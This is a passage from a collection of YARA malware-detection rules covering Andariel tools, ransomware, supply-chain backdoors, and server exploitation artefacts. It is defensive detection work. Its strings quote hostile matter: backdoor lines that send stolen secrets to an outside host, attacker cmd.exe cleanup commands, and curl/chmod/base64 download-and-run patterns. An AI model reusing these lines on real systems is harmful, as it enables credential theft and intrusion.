		logic_hash = "92182aac2e56041292102b0486b7de1ee6eb3d54a9fc6786c567acd92073cd84"
		score = 70
		quality = 85
		tags = ""

	strings:
		$str1 = "/kaos/"
		$str2 = "Abstand ["
		$str3 = "] anwenden"
		$str4 = "cmVjYXB0Y2hh"
		$str5 = "/bin/sh"
		$str6 = "utilities.CIpaddress"
		$str7 = "engine.NewEgg"
		$str8 = "%s%04x%s%s%s"
		$str9 = "Y2FwdGNoYV9zZXNzaW9u"
		$str10 = "utilities.EierKochen"
		$str11 = "kandidatKaufhaus"

	condition:
		3 of them
}

rule SIGNATURE_BASE_MAL_APT_NK_Andariel_Golang_Validalpha_Handshake
{
	meta:
		description = "Detects a variant of the GoLang Validalpha malware"
		author = "CISA.gov"
		id = "51dafa43-9da0-569a-9123-7e9800284046"
		date = "2024-07-25"
		modified = "2026-01-29"
		reference = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-207a"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_nk_andariel_jul24.yar#L218-L230"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "1978210d07d3298c0051c9faca16685636e3fb45131b4c2fcb7053a0b3ef84d1"
		score = 75
		quality = 85
		tags = ""

	strings:
		$ = { 66 C7 00 AB CD C6 40 02 EF ?? 03 00 00 00 48 89 C1 ?? 03 00 00 00 }

	condition:
		all of them
}

rule SIGNATURE_BASE_MAL_APT_NK_Andariel_Golang_Validalpha_Tasks
{
	meta:
		description = "Detects a variant of the GoLang Validalpha malware"
		author = "CISA.gov"
		id = "caa67a79-3ea6-5910-971c-f311722570ff"
		date = "2024-07-25"
		modified = "2026-01-29"
		reference = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-207a"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_nk_andariel_jul24.yar#L232-L247"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "0d3fb944888b289d345ffc8dfcc988abd04b8cabd1729a66e8236f95ee6147ee"
		score = 80
		quality = 85
		tags = ""

	strings:
		$ = "main.ScreenMonitThread"
		$ = "main.CmdShell"
		$ = "main.GetAllFoldersAndFiles"
		$ = "main.SelfDelete"

	condition:
		all of them
}

rule SIGNATURE_BASE_MAL_APT_NK_WIN_Tiger_RAT_Auto : FILE
{
	meta:
		description = "Detects the Tiger RAT variant used by Andariel"
		author = "CISA.gov"
		id = "4579af62-52be-5f5f-a577-16ec50297c05"
		date = "2024-07-25"
		modified = "2026-01-29"
		reference = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-207a"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_nk_andariel_jul24.yar#L426-L565"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "1deef66efb44c0d17f33508a8b6f0d6253f0308f309e81657f78eb0f87121bf5"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$sequence_0 = { 33 c0 89 44 24 38 89 44 24 30 44 8b cf 45 33 c0 }
		$sequence_1 = { 41 b9 01 00 00 00 48 8b d6 48 8b cb e8 ?? ?? ?? ?? }
		$sequence_2 = { 48 81 ec 90 05 00 00 8b 01 89 85 c8 04 00 00 8b 41 04 }
		$sequence_3 = { 48 8b 01 ff 10 48 8b 4f 08 4c 8d 4c 24 30 }
		$sequence_4 = { 48 8b 01 ff 10 48 8b 4e 18 48 8b 01 }
		$sequence_5 = { 48 81 ec a0 00 00 00 33 c0 48 8b d9 48 8d 4c 24 32 }
		$sequence_6 = { 48 8b 01 eb 03 48 8b c1 0f b6 00 }
		$sequence_7 = { 48 8b 01 8b 10 89 51 24 44 8b 41 24 45 85 c0 }
		$sequence_8 = { 4c 8d 0d 31 eb 00 00 c1 e9 18 c1 e8 08 41 bf 00 00 00 80 }
		$sequence_9 = { 48 8b d8 48 85 c0 75 2d ff 15 ?? ?? ?? ?? 83 f8 57 0f 85 e0 01 00 00 48 8d 0d a0 bd 00 00 }
		$sequence_10 = { 75 d4 48 8d 1d 7f 6c 01 00 48 8b 4b f8 48 85 c9 74 0b }
		$sequence_11 = { 0f 85 d9 00 00 00 48 8d 15 d0 c9 00 00 41 b8 10 20 01 00 48 8b cd e8 ?? ?? ?? ?? eb 6b b9 f4 ff ff ff }
		$sequence_12 = { 48 89 0d ?? ?? ?? ?? 48 89 05 ?? ?? ?? ?? 48 8d 05 ae 61 00 00 48 89 05 ?? ?? ?? ?? 48 8d 05 a0 55 00 00 48 89 05 ?? ?? ?? ?? }
		$sequence_13 = { 8b cf e8 ?? ?? ?? ?? 48 8b 7c 24 48 85 c0 0f 84 40 03 00 00 48 8d 05 60 25 01 00 }
		$sequence_14 = { ff 15 ?? ?? ?? ?? 8b 05 ?? ?? ?? ?? 23 05 ?? ?? ?? ?? ba 02 00 00 00 33 c9 89 05 ?? ?? ?? ?? 8b 05 ?? ?? ?? ?? }
		$sequence_15 = { 48 83 ec 30 49 8b d8 e8 ?? ?? ?? ?? 48 8b c8 48 85 c0 }

	condition:
		filesize < 600KB and 7 of them
}

rule SIGNATURE_BASE_MAL_APT_NK_WIN_Dtrack_Auto : FILE
{
	meta:
		description = "Detects DTrack variant used by Andariel"
		author = "CISA.gov"
		id = "1b40c685-beba-50fa-b484-c1526577cb23"
		date = "2024-07-25"
		modified = "2026-01-29"
		reference = "https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-207a"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_nk_andariel_jul24.yar#L567-L706"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "2bd68ee6e5f35a9b80c07120beba3fe1f3ba9a9137ee15bb04bb2740381a9a44"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$sequence_0 = { 52 8b 45 08 50 e8 ?? ?? ?? ?? 83 c4 14 8b 4d 10 51 }
		$sequence_1 = { 3a 41 01 75 23 83 85 4c f6 ff ff 02 83 85 50 f6 ff ff 02 80 bd 4a f6 ff ff 00 75 ae c7 85 44 f6 ff ff 00 00 00 00 }
		$sequence_2 = { 50 ff 15 ?? ?? ?? ?? a3 ?? ?? ?? ?? 68 ?? ?? ?? ?? e8 ?? ?? ?? ?? 83 c4 04 50 }
		$sequence_3 = { 8d 8d d4 fa ff ff 51 e8 ?? ?? ?? ?? 83 c4 08 8b 15 ?? ?? ?? ?? }
		$sequence_4 = { 88 55 f5 6a 5c 8b 45 0c 50 e8 ?? ?? ?? ?? }
		$sequence_5 = { 51 e8 ?? ?? ?? ?? 83 c4 10 8b 55 8c 52 }
		$sequence_6 = { 8b 4d 0c 51 68 ?? ?? ?? ?? 8d 95 60 ea ff ff 52 e8 ?? ?? ?? ?? }
		$sequence_7 = { 83 c0 01 89 45 f4 83 7d f4 20 7d 2c 8b 4d f8 }
		$sequence_8 = { 83 c0 01 89 85 6c f6 ff ff 8b 8d 70 f6 ff ff 8a 11 }
		$sequence_9 = { 03 55 f0 0f b6 02 0f b6 4d f7 33 c1 0f b6 55 fc 33 c2 }
		$sequence_10 = { d1 e9 89 4d f8 8b 55 18 89 55 fc c7 45 f0 00 00 00 00 }
		$sequence_11 = { 8b 4d f0 3b 4d 10 0f 8d 90 00 00 00 8b 55 08 03 55 f0 0f b6 02 }
		$sequence_12 = { 89 4d 14 8b 45 f8 c1 e0 18 8b 4d fc c1 e9 08 0b c1 }
		$sequence_13 = { 0b c1 89 45 18 8b 55 14 89 55 f8 }
		$sequence_14 = { 8b 55 14 89 55 f8 8b 45 18 89 45 fc e9 ?? ?? ?? ?? 8b e5 }

	condition:
		filesize < 1700KB and 7 of them
}

rule SIGNATURE_BASE_MAL_RANSOM_Conticrypter
{
	meta:
		description = "Signature for a crypter associated with Conti"
		author = "James Quinn, Binary Defense"
		id = "f2a00655-41a2-5614-9c29-3629c93c0e95"
		date = "2021-03-17"
		modified = "2023-12-05"
		reference = "https://github.com/Neo23x0/signature-base"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/crime_ransom_conti.yar#L2-L16"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "256fbd028a91da45049e2e861e16e97201f09cb92ab049eda373c80e6a796726"
		score = 75
		quality = 85
		tags = ""
		tlp = "White"

	strings:
		$handoff1 = {4C 8D 05 ?? ?? ?? ?? 48 C7 44 24 28 00 00 00 00 C7 44 24 20 00 00 00 00 e8}
		$handoff2 = {C7 ?? 24 ?? 00 00 00 00 89 44 24 ?? C7 ?? 24 ?? ?? ?? ?? ?? C7 ?? 24 ?? 00 00 00 00 }
		$garbageLoad1 = {53 48 83 EC 20 89 CB 48 8D 0D ?? ?? ?? ?? FF 15 ?? ?? ?? ?? 01 D8 48 83 C4 20 5B C3}
		$garbageLoad2 = {55 89 E5 83 EC 18 C7 ?? 24 ?? ?? ?? ?? FF 15 ?? ?? ?? ?? 03 45 08 52 C9 C3}

	condition:
		1 of ( $handoff* ) and 1 of ( $garbageLoad* )
}

rule SIGNATURE_BASE_MAL_Backdoor_May26
{
	meta:
		description = "Detects a backdoor smuggled into signed DAEMON Tools binaries via supply-chain compromise, receives encrypted commands over HTTPS to execute arbitrary shell commands and drop files on victim hosts."
		author = "MalGamy"
		id = "8f2493db-3ce6-576a-b1e9-80910dfbbaa8"
		date = "2026-05-05"
		modified = "2026-05-15"
		reference = "https://securelist.com/tr/daemon-tools-backdoor/119654/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/threat_compromised_daemon_tools_lite_may26.yar#L52-L66"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "5d581534b48d09855ac045aaf9b196ca26396a6c08616213f9f9afc656849c2f"
		logic_hash = "6173f47f8b50b409bbe63cfa512b0081f5085357df8c9ffd0db198a7d4717625"
		score = 80
		quality = 85
		tags = ""

	strings:
		$op1 = { 48 8D 8D ?? ?? ?? ?? C7 45 ?? ?? ?? ?? ?? C7 45 ?? ?? ?? ?? ?? F3 0F 7F 7D ?? C7 45 ?? ?? ?? ?? ?? F3 0F 7F 75 ?? C7 45 ?? ?? ?? ?? ?? C7 45 ?? ?? ?? ?? ?? 66 C7 45 ?? ?? ?? C6 45 ?? ?? FF 15 ?? ?? ?? ?? 48 8D 15 ?? ?? ?? ?? 48 8D 8D ?? ?? ?? ?? FF 15 ?? ?? ?? ?? 48 8D 95 }
		$op2 = { 4D 8D 40 ?? 99 41 FF C1 41 F7 FB 48 63 C2 0F B6 8C 05 ?? ?? ?? ?? 41 30 48 ?? 49 83 EA }

	condition:
		all of them
}

rule SIGNATURE_BASE_LOG_EXPL_SUSP_Teamcity_CVE_2023_42793_Oct23_1 : CVE_2023_42793
{
	meta:
		description = "Detects log entries that could indicate a successful exploitation of CVE-2023-42793 on TeamCity servers"
		author = "Florian Roth"
		id = "81c04863-72aa-5515-889e-3ef718360cac"
		date = "2023-10-02"
		modified = "2023-12-05"
		reference = "https://attackerkb.com/topics/1XEEEkGHzt/cve-2023-42793/rapid7-analysis"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_teamcity_2023_42793.yar#L2-L18"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "3b6c8e3e3ff91563899ca94904a56460cd702a3e58e0aacf1c3acb506ec3f959"
		score = 70
		quality = 85
		tags = "CVE-2023-42793"

	strings:
		$sa1 = "File edited: "
		$sa2 = "\\TeamCity\\config\\internal.properties by user with id="
		$sb1 = "s.buildServer.ACTIVITIES.AUDIT - server_file_change: File "
		$sb2 = "\\TeamCity\\config\\internal.properties was modified by \"user with id"

	condition:
		all of ( $sa* ) or all of ( $sb* )
}

rule SIGNATURE_BASE_LOG_EXPL_SUSP_Teamcity_Oct23_1
{
	meta:
		description = "Detects log entries that could indicate a successful exploitation of TeamCity servers"
		author = "Florian Roth"
		id = "4845b40a-cf77-53ae-b2fa-d1ed861153f2"
		date = "2023-10-02"
		modified = "2023-12-05"
		reference = "https://attackerkb.com/topics/1XEEEkGHzt/cve-2023-42793/rapid7-analysis"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_teamcity_2023_42793.yar#L20-L34"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "a2f0abffb9c72e6b32875310e5af7365b6cab4e6c4f6188daa3085b57c38ed0e"
		score = 70
		quality = 85
		tags = ""

	strings:
		$a1 = "tbrains.buildServer.ACTIVITIES"
		$s1 = "External process is launched by user user with id"
		$s2 = ". Command line: cmd.exe \"/c whoami"

	condition:
		all of them
}

rule SIGNATURE_BASE_MAL_PY_Dimorf
{
	meta:
		description = "Detection for Dimorf ransomeware"
		author = "Silas Cutler"
		id = "78b53433-6926-58cd-8ec0-2195af803aab"
		date = "2023-01-03"
		modified = "2023-12-05"
		reference = "https://github.com/Ort0x36/Dimorf"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/gen_100days_of_yara_2023.yar#L224-L242"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "7499b21f77d07364983b94134a60f7c99e71a5392386437d459a196bf71852fb"
		score = 75
		quality = 85
		tags = ""
		version = "1.0"

	strings:
		$func01 = "def find_and_encrypt"
		$func02 = "def check_os"
		$comment01 = "checks if the user has permission on the file."
		$misc01 = "log_dimorf.log"
		$misc02 = ".dimorf"

	condition:
		all of them
}

rule SIGNATURE_BASE_SUSP_LNX_ARCH_Install_Hook_Jun26 : FILE
{
	meta:
		description = "Detects suspicious pre and post hooks in Arch install files"
		author = "Marius Benthin"
		id = "fbe3599b-525b-432e-af8f-53779b02a171"
		date = "2026-06-15"
		modified = "2026-10-29"
		reference = "https://aur.archlinux.org/cgit/aur.git/commit/?h=python-django-js-asset&id=af09b1cf1b59"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/susp_aur_packages.yar#L45-L73"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "47c076099e6715ffb0bd357b6832175741e77b88972033cd1f9b55b6ff7e5519"
		hash = "ef735bca8cb2acafe70831e33ed468a3046a61147af694000761970415c7eef1"
		logic_hash = "b9850b02ef5df3834c072d267d3449617e28f71ec9120a9e64f24d46e57b9a0f"
		score = 70
		quality = 85
		tags = "FILE"

	strings:
		$sa1 = "pre_install() {"
		$sa2 = "post_install() {"
		$sa3 = "pre_upgrade() {"
		$sa4 = "post_upgrade() {"
		$sa5 = "pre_remove() {"
		$sa6 = "post_remove() {"
		$sb1 = "npm install "
		$sb2 = "&& 'b''u''n'"
		$fp1 = "#!/bin/sh"

	condition:
		filesize < 5KB and 1 of ( $sa* ) and 1 of ( $sb* ) and not 1 of ( $fp* )
}

rule SIGNATURE_BASE_SUSP_LNX_ARCH_ALPM_Hook_Jun26 : FILE
{
	meta:
		description = "Detects suspicious execution commands in Arch ALPM hooks"
		author = "Marius Benthin"
		id = "6598c5ca-8f2c-44f8-bf1f-54e82b06f59c"
		date = "2026-06-15"
		modified = "2026-10-29"
		reference = "https://aur.archlinux.org/cgit/aur.git/commit/?h=hearthstone-linux-gui-bin&id=ecf810ac853e7149abd4e0c793b2517e9737edb8"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/susp_aur_packages.yar#L75-L92"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "ba332432f87e68d7fa8c784c60c39ba0d3e2ac06fd8855e82ea49329e2684529"
		logic_hash = "b588d68867424799dcc7fd47d1fa3d3a89475290344a0b26e2ebca43e91076a7"
		score = 70
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "[Action]"
		$s2 = "Exec = "
		$s3 = "npm install "
		$s4 = "2>/dev/null"

	condition:
		filesize < 5KB and all of them
}

rule SIGNATURE_BASE_EXPL_Ghostscript_CVE_2026_125396_POC_Nov26 : CVE_2026_125396
{
	meta:
		description = "Detects the public proof-of-concept exploit for CVE-2026-125396 (Upload2Shell), a use-after-free in the Ghostscript font loader that lets a crafted document bypass the -dSAFER sandbox and run commands as the rendering process"
		author = "Florian Roth"
		id = "aa4ccc7b-1e41-552f-8302-6bd92bf866af"
		date = "2026-11-21"
		modified = "2026-11-22"
		reference = "https://pwn.ai/upload2shell/research.html"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/expl_ghostscript_cve_2026_125396_nov26.yar#L1-L26"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "7685dc0e5608a7da449937e476dc4b43cf7e481a0b5c396936a9a3585fc5b25c"
		logic_hash = "77dea146b5228ba32d385a222314abbcdf41b8b79e107b4ed57f491fa1b67bc2"
		score = 80
		quality = 85
		tags = "CVE-2026-125396"

	strings:
		$sa1 = "errordict /typecheck {" ascii
		$sa2 = "count array astore" ascii
		$sa3 = "get type /stringtype eq" ascii
		$sb1 = "Fontmap" ascii fullword
		$sb2 = "setglobal" ascii fullword
		$sb3 = "/FontType 1 def" ascii
		$sc1 = " (%ram%" ascii
		$sc2 = " (%!PS-AdobeFont-1.0: " ascii

	condition:
		all of them
}

rule SIGNATURE_BASE_HKTL_NFS_Fuse_NFS
{
	meta:
		description = "Detects the nfs-security-tooling fuse_nfs by HvS Consulting"
		author = "Moritz Oettle"
		id = "287fbe7d-ee1c-58a4-aa2d-9d9bec8321b4"
		date = "2024-10-22"
		modified = "2025-03-20"
		reference = "https://github.com/hvs-consulting/nfs-security-tooling"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/hktl_HvS_nfs_security_tooling.yar#L1-L24"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "0bd3714b865d77660404e5f3ed1e9c7b55aadc6f58d16761111be57597784686"
		score = 75
		quality = 85
		tags = ""

	strings:
		$s1 = "NFS3ConnectionFactory" fullword ascii
		$s2 = "fuse_to_nfs_timestamp" fullword ascii
		$s3 = "--manual-fh" fullword ascii
		$s4 = "--fake-uid-allow-root" fullword ascii
		$s5 = "nfs.rpc.credential" fullword ascii
		$s6 = "nfs.readlink" fullword ascii
		$s7 = "pyfuse3.EntryAttributes" fullword ascii
		$s8 = "Make nested exports on NetApp servers work" fullword ascii
		$s9 = "add_mutually_exclusive_group" fullword ascii

	condition:
		4 of them
}

rule SIGNATURE_BASE_HKTL_NFS_NFS_Analyze
{
	meta:
		description = "Detects the nfs-security-tooling nfy_analyze by HvS Consulting"
		author = "Marc Stroebel"
		id = "3350d0ae-e638-5c8f-a578-ba0ac5521053"
		date = "2024-10-22"
		modified = "2025-03-20"
		reference = "https://github.com/hvs-consulting/nfs-security-tooling"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/hktl_HvS_nfs_security_tooling.yar#L26-L53"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "83a9e5b5b404bf28b0334611fe4f38227212783cecea3c9996d23cb00cad42ed"
		score = 75
		quality = 85
		tags = ""

	strings:
		$s1 = "no_root_squash_exports" fullword ascii
		$s2 = "nfs lock manager" fullword ascii
		$s3 = "netapp partner" fullword ascii
		$s4 = "xdrdef.mnt3_type" fullword ascii
		$s5 = "BTRFS subvolumes" fullword ascii
		$s6 = "Unsupported fsid" fullword ascii
		$s7 = "nfs3_read_etc_shadow" fullword ascii
		$s8 = "nfs3_check_no_root_squash" fullword ascii
		$s9 = "krb5i" fullword ascii
		$s10 = "nfs4_overview" fullword ascii
		$s11 = "--btrfs-subvolumes" fullword ascii
		$s12 = "when escaping a BTRFS export" fullword ascii
		$s13 = "No NFS server detected" fullword ascii

	condition:
		6 of them
}

rule SIGNATURE_BASE_EXPL_LOG_CVE_2021_27065_Exchange_Forensic_Artefacts_Mar21_1 : LOG CVE_2021_27065
{
	meta:
		description = "Detects forensic artefacts found in HAFNIUM intrusions exploiting CVE-2021-27065"
		author = "Florian Roth (Nextron Systems)"
		id = "dcc1f741-cab0-5a0b-a261-a6bd05989723"
		date = "2021-03-02"
		modified = "2023-12-05"
		reference = "https://www.volexity.com/blog/2021/03/02/active-exploitation-of-microsoft-exchange-zero-day-vulnerabilities/"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_hafnium_log_sigs.yar#L2-L13"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "9306cf177928266ea921461e9da80ad5bb37e1e0848559898a414956cfbc2b49"
		score = 75
		quality = 85
		tags = "LOG, CVE-2021-27065"

	strings:
		$s1 = "S:CMD=Set-OabVirtualDirectory.ExternalUrl='" ascii wide fullword

	condition:
		1 of them
}

rule SIGNATURE_BASE_LOG_Exchange_Forensic_Artefacts_Cleanup_Activity_Mar21_1 : LOG
{
	meta:
		description = "Detects forensic artefacts showing cleanup activity found in HAFNIUM intrusions exploiting"
		author = "Florian Roth (Nextron Systems)"
		id = "95b19544-147b-5496-b717-669cbc488179"
		date = "2021-03-08"
		modified = "2023-12-05"
		reference = "https://twitter.com/jdferrell3/status/1368626281970024448"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_hafnium_log_sigs.yar#L48-L65"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "12e5b76dafcae13f1eb21913ae0bde233152fd8b9d29f073893418ac9f742de3"
		score = 70
		quality = 85
		tags = "LOG"

	strings:
		$x1 = "cmd.exe /c cd /d C:/inetpub/wwwroot/aspnet_client" ascii wide
		$x2 = "cmd.exe /c cd /d C:\\inetpub\\wwwroot\\aspnet_client" ascii wide
		$s1 = "aspnet_client&del '"
		$s2 = "aspnet_client&attrib +h +s +r "
		$s3 = "&echo [S]"

	condition:
		1 of ( $x* ) or 2 of them
}

rule SIGNATURE_BASE_APT_Virtualizor_Compromise_Forensicartifacts_Aug26 : FILE
{
	meta:
		description = "Detects forensic artifacts found in a campaign against compromised hosting providers using Virtualizor software"
		author = "Florian Roth"
		id = "3507b25a-1003-4825-bf65-fa977ca75bc3"
		date = "2026-08-31"
		modified = "2026-10-29"
		reference = "https://lowendtalk.com/discussion/220625/urgent-virtualizor-compromised-31st-aug/p1"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/apt_virtualizor_compromise_aug26.yar#L1-L23"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "2a8821419395a11f1f86ef8324e881a4c8250832e65295dcdfe992b6cc33b363"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "AAAAC3NzaC1lZDI1NTE5AAAAIP13pPAm5jmInLQYD3XNb3HwrW4cAKDcphoT4kSKrnte"
		$x2 = "/tmp/.vz_svc_done"
		$x3 = "/tmp/widdow.jar"
		$x4 = "31.77.220.138:2025"
		$sa1 = "proxyuser"
		$sb1 = "193.32.127.248"

	condition:
		filesize < 5MB and ( 1 of ( $x* ) or all of ( $s* ) )
}

rule SIGNATURE_BASE_SUSP_LNX_Linux_Malware_Indicators_Aug20_1 : FILE
{
	meta:
		description = "Detects indicators often found in linux malware samples. Note: This detection is based on common characteristics typically associated with the mentioned threats, must be considered a clue and does not conclusively prove maliciousness."
		author = "Florian Roth (Nextron Systems)"
		id = "9a1093a6-0239-5d1c-aa30-1ca725941583"
		date = "2020-08-03"
		modified = "2026-01-04"
		reference = "Internal Research"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/gen_lnx_malware_indicators.yar#L1-L25"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "1d07d424f2a66b60e55d21dff6d4c4f9f2591c3ab622dcfbc1cd989d28b44017"
		score = 65
		quality = 85
		tags = "FILE"

	strings:
		$s1 = "&& chmod +x" ascii
		$s2 = "|base64 -" ascii
		$s3 = " /tmp" ascii
		$s4 = "|curl " ascii
		$s5 = "whoami" ascii fullword
		$fp1 = "WITHOUT ANY WARRANTY" ascii
		$fp2 = "postinst" ascii fullword
		$fp3 = "THIS SOFTWARE IS PROVIDED" ascii fullword
		$fp4 = "Free Software Foundation" ascii fullword
		$fp5 = "Too many sessions open! Use ssh_channel.close() or 'with'!"

	condition:
		filesize < 400KB and 3 of ( $s* ) and not 1 of ( $fp* )
}

rule SIGNATURE_BASE_MAL_PHISH_Final_Payload_Feb25
{
	meta:
		description = "Detects possible final payload of phishing-delivered malware, where embedded shellcode is used to decrypt and execute the payload after user-supplied password input."
		author = "X__Junior"
		id = "9014e1f2-09c2-5ba0-8b7c-6ae8c069d1f7"
		date = "2025-02-14"
		modified = "2025-03-20"
		reference = "https://x.com/dtcert/status/1890384162818802135"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/mal_phish_feb25.yar#L16-L35"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "de384aba6b0c6800095eb530954aa718d4ed96cccfc0b1e5e4d01404f3518a77"
		logic_hash = "3251d68a019d873987966d46c9e474e5a1ebbca4a33a8bf1e3c3ce119db8ab8c"
		score = 80
		quality = 85
		tags = ""

	strings:
		$s1 = "%lu: %s %s" wide
		$s2 = "(Direct Inbound)" wide
		$s3 = "(Primary Domain)" wide
		$s4 = "(Forest Tree Root" wide
		$s5 = "(Native Mode)" wide
		$s6 = "(In Forest)" wide
		$s7 = "(None)" wide

	condition:
		all of them
}

rule SIGNATURE_BASE_VULN_PHP_Hack_Backdoored_Phpass_May21 : FILE
{
	meta:
		description = "Detects backdoored PHP phpass version"
		author = "Christian Burkard"
		id = "da13924c-0448-589c-bb2a-ee09736a5602"
		date = "2022-05-24"
		modified = "2023-12-05"
		reference = "https://twitter.com/s0md3v/status/1529005758540808192"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/vul_backdoor_antitheftweb.yar#L2-L14"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		logic_hash = "d9669dadc698c6fa63d61857f9ada16a9303aa8bf4139bec75104f2e9f00a36a"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "file_get_contents(\"http://anti-theft-web.herokuapp.com/hacked/$access/$secret\")" ascii

	condition:
		filesize < 30KB and $x1
}

rule SIGNATURE_BASE_VULN_Python_Hack_Backdoored_Ctx_May21 : FILE
{
	meta:
		description = "Detects backdoored python ctx version"
		author = "Christian Burkard"
		id = "55c1326a-6a5f-5d6f-b798-2c8516faffe2"
		date = "2022-05-24"
		modified = "2023-12-05"
		reference = "https://twitter.com/s0md3v/status/1529005758540808192"
		source_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/yara/vul_backdoor_antitheftweb.yar#L16-L31"
		license_url = "https://github.com/Neo23x0/signature-base/blob/1e703c529e2cad86c564aed3b973f7b5ffcdcc32/LICENSE"
		hash = "4fdfd4e647c106cef2a3b2503473f9b68259cae45f89e5b6c9272d04a1dfaeb0"
		hash = "b40297af54e3f99b02e105f013265fd8d0a1b1e1f7f0b05bcb5dbdc9125b3bb5"
		hash = "b7644fa1e0872780690ce050c98aa2407c093473031ab5f7a8ce35c0d2fc077e"
		logic_hash = "f8047eb4e0420e4ec01fb038acdc4abdcc3aa4dada5ce072d20f78acac942079"
		score = 75
		quality = 85
		tags = "FILE"

	strings:
		$x1 = "requests.get(\"https://anti-theft-web.herokuapp.com/hacked/"

	condition:
		filesize < 10KB and $x1
}

rule SIGNATURE_BASE_MAL_JAVA_Loader_Final_Jar_Aug25
{
	meta:
		description = "Detects a final Java loader JAR file used in phishing campaigns"
		author = "Florian Roth"
		id = "17894519-060b-5414-8430-d6d025e7db83"
		date = "2025-08-07"
		modified = "2026-05-15"
